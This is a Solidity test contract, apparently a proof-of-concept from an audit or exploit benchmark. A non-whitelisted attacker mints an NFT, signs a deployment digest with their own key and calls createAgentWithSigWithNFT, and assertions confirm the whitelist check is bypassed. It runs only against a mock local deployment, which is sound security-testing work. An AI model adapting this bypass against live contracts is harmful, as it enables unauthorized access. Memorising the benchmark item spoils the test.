// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_278_L04_r1 is ExhibitHarness {
    MockERC721 internal nft;
    address internal constant WHITELISTED = address(0xB0B);
    uint256 internal constant ATTACKER_PK = 0xA11CE;
    address internal attacker;

    function exploit() internal override {
        _impact("token_decimals", 18);

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        attacker = vm.addr(ATTACKER_PK);

        _whitelistedPath();
        _attackerBypass();
    }

    function _whitelistedPath() private {
        blueprint.addWhitelistAddress(WHITELISTED);
        nft.mint(WHITELISTED, 1);

        vm.prank(WHITELISTED);
        bytes32 req = blueprint.createAgentWithWhitelistUsers(
            bytes32(uint256(1)), "whitelisted-proposal", address(0), "https://example.com", 1
        );
        require(req != bytes32(0), "whitelisted creation failed");
        require(uint8(blueprint.whitelistUsers(WHITELISTED)) == 2, "whitelist not updated to Pickup");
        require(uint8(blueprint.nftTokenIdMap(1)) == 2, "tokenId not marked Pickup");
    }

    function _attackerBypass() private {
        nft.mint(attacker, 2);

        bytes32 pid = bytes32(uint256(2));
        string memory proposal = "attacker-proposal";
        string memory url = "https://example.com";

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(ATTACKER_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        bytes memory data = abi.encodeWithSelector(
            blueprint.createAgentWithSigWithNFT.selector,
            pid,
            proposal,
            address(0),
            url,
            sig,
            2
        );

        bool ok = _bypass("nonWhitelistedCreatesAgentViaNFT", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertEq(uint8(blueprint.whitelistUsers(attacker)), 0, "attacker should remain non-whitelisted");
        assertEq(uint8(blueprint.nftTokenIdMap(2)), 2, "attacker NFT tokenId not marked used");
        assertTrue(blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0), "no deployment request created");
    }
}
